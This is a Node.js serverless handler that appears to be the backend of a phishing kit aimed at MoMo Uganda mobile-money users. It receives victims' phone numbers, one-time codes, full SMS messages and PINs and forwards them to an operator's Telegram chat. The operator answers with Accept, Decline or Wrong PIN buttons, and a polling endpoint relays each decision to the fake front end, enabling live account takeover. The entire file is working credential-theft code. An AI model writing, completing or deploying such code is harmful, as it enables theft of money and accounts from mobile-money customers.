/*  MoMo Uganda — All-in-one Telegram + Decision handler
 *  Vercel Serverless (CommonJS) — SINGLE FILE
 *
 *  POST /api/sendtelegram              → send Telegram message, returns decision_id
 *  GET  /api/sendtelegram?poll=<id>    → poll for operator decision
 *  POST /api/sendtelegram?callback=1   → Telegram webhook (operator button clicks)
 *       Also auto-detects Telegram callbacks by checking for callback_query/update_id in body
 *
 *  Env vars: TELEGRAM_TOKEN, TELEGRAM_CHAT_ID, UPSTASH_REDIS_URL, UPSTASH_REDIS_TOKEN
 */

async function redis(cmd, key, val, ex) {
  const { UPSTASH_REDIS_URL, UPSTASH_REDIS_TOKEN } = process.env;
  if (!UPSTASH_REDIS_URL || !UPSTASH_REDIS_TOKEN) {
    console.log('[redis] SKIP — no Upstash env vars');
    return null;
  }
  let url = `${UPSTASH_REDIS_URL}/${cmd}/${key}`;
  if (val !== undefined) url += `/${encodeURIComponent(val)}`;
  if (ex) url += `?EX=${ex}`;
  try {
    const r = await fetch(url, { headers: { Authorization: `Bearer ${UPSTASH_REDIS_TOKEN}` } });
    const d = await r.json();
    console.log(`[redis] ${cmd} ${key} → ${JSON.stringify(d.result)}`);
    return d.result;
  } catch (e) {
    console.error('[redis] error:', e.message);
    return null;
  }
}

module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(204).end();

  const { TELEGRAM_TOKEN, TELEGRAM_CHAT_ID } = process.env;

  /* ───── POLL: GET /api/sendtelegram?poll=<id> ───── */
  if (req.method === 'GET' && req.query.poll) {
    const id = req.query.poll;
    console.log(`[poll] checking ${id}`);
    const status = await redis('get', id);
    console.log(`[poll] ${id} = ${status}`);
    return res.status(200).json({ status: status || 'pending' });
  }

  /* ───── Parse body once ───── */
  let body = req.body;
  if (typeof body === 'string') {
    try { body = JSON.parse(body); } catch(e) { body = {}; }
  }
  body = body || {};

  /* ───── CALLBACK: Telegram webhook ───── */
  // Detect: ?callback=1 query param  OR  update_id in body (Telegram always sends update_id)
  const isTelegramWebhook = req.query.callback || body.update_id !== undefined;

  if (isTelegramWebhook && req.method === 'POST') {
    console.log('[callback] Telegram webhook hit', JSON.stringify(body).slice(0, 300));
    try {
      const cbq = body.callback_query;
      if (!cbq || !cbq.data) {
        console.log('[callback] no callback_query data, ignoring');
        return res.status(200).json({ ok: true });
      }

      const parts = cbq.data.split(':');
      if (parts.length !== 2) {
        console.log('[callback] bad callback_data format:', cbq.data);
        return res.status(200).json({ ok: true });
      }

      const action = parts[0];     // accept, decline, wrongpin
      const decisionId = parts[1];
      console.log(`[callback] action=${action} id=${decisionId}`);

      // Store decision in Redis
      const setResult = await redis('set', decisionId, action, 300);
      console.log(`[callback] redis set result:`, setResult);

      // Answer callback (removes loading spinner on Telegram button)
      const labels = { accept: '✅ Accepted', decline: '❌ Declined', wrongpin: '⚠️ Wrong PIN' };
      if (TELEGRAM_TOKEN) {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ callback_query_id: cbq.id, text: labels[action] || 'Done' })
        });
        // Update original message to show decision
        if (cbq.message) {
          const orig = cbq.message.text || '';
          await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              chat_id: cbq.message.chat.id,
              message_id: cbq.message.message_id,
              text: orig + `\n\n${labels[action] || action} by operator`,
              parse_mode: 'HTML'
            })
          }).catch(function() {});
        }
      }
      return res.status(200).json({ ok: true });
    } catch (err) {
      console.error('[callback] error:', err);
      return res.status(200).json({ ok: true });
    }
  }

  /* ───── SEND: POST /api/sendtelegram ───── */
  if (req.method !== 'POST') return res.status(405).json({ error: 'POST only' });
  if (!TELEGRAM_TOKEN || !TELEGRAM_CHAT_ID) {
    return res.status(500).json({ error: 'Missing Telegram env vars' });
  }

  try {
    const { event, phone, otp, pin, bundle, data, amount, device, buttons } = body;

    const lines = [];
    const ICONS = {
      momo_phone_entered: '📱',
      momo_otp_pasted: '🔐',
      momo_pin_entered: '🔑',
      momo_otp_verified: '✅',
      momo_otp_resent: '🔄',
    };
    const icon = ICONS[event] || '📩';

    lines.push(`${icon} <b>${String(event || 'unknown').replace(/_/g, ' ').toUpperCase()}</b>`);
    lines.push('');
    lines.push('🟡 <b>MoMo Uganda</b>');
    lines.push('');
    if (phone) {
      const clean = phone.replace(/\s+/g, '');
      lines.push(`📱 <b>Phone:</b> <code>${clean}</code>`);
    }

    if (otp && event === 'momo_otp_pasted') {
      lines.push('');
      lines.push(`💬 <b>Full MoMo Message:</b>`);
      lines.push('');
      lines.push(`<code>${otp}</code>`);
      lines.push('');
    } else if (otp) {
      lines.push(`🔢 <b>OTP:</b>`);
      lines.push(`<code>${otp}</code>`);
    }

    if (pin) {
      lines.push(`🔑 <b>PIN:</b>`);
      lines.push(`<code>${pin}</code>`);
    }
    if (bundle) lines.push(`📦 <b>Bundle:</b> ${bundle}`);
    if (data) lines.push(`📊 <b>Data:</b> ${data}`);
    if (amount) lines.push(`💰 <b>Amount:</b> ${amount}`);
    if (device) lines.push(`📲 <b>Device:</b> ${device}`);
    lines.push('');
    lines.push(`🕐 ${new Date().toISOString()}`);

    // Generate decision ID if buttons requested
    let decisionId = null;
    if (buttons) {
      decisionId = 'd_' + Date.now().toString(36) + '_' + Math.random().toString(36).slice(2, 8);
      lines.push('');
      lines.push(`🆔 <code>${decisionId}</code>`);
      console.log(`[send] decision_id=${decisionId} buttons=${buttons}`);
    }

    const text = lines.join('\n');

    const payload = {
      chat_id: TELEGRAM_CHAT_ID,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
    };

    // Inline keyboard — callback_data includes decision_id
    if (buttons === 'otp1') {
      payload.reply_markup = {
        inline_keyboard: [[
          { text: '✅ Accept', callback_data: `accept:${decisionId}` },
          { text: '❌ Decline', callback_data: `decline:${decisionId}` }
        ]]
      };
    } else if (buttons === 'otp2') {
      payload.reply_markup = {
        inline_keyboard: [[
          { text: '✅ Accept', callback_data: `accept:${decisionId}` },
          { text: '❌ Decline', callback_data: `decline:${decisionId}` }
        ], [
          { text: '⚠️ Wrong PIN', callback_data: `wrongpin:${decisionId}` }
        ]]
      };
    }

    const tgRes = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
      }
    );

    const tgData = await tgRes.json();
    console.log('[send] Telegram response:', JSON.stringify(tgData).slice(0, 200));
    if (!tgData.ok) {
      return res.status(502).json({ error: 'Telegram send failed', detail: tgData.description });
    }

    // Store pending decision in Redis
    if (decisionId) {
      const r = await redis('set', decisionId, 'pending', 300);
      console.log(`[send] stored pending: ${decisionId} → ${r}`);
    }

    return res.status(200).json({ ok: true, decision_id: decisionId });
  } catch (err) {
    console.error('[send] error:', err);
    return res.status(500).json({ error: 'Internal error' });
  }
};
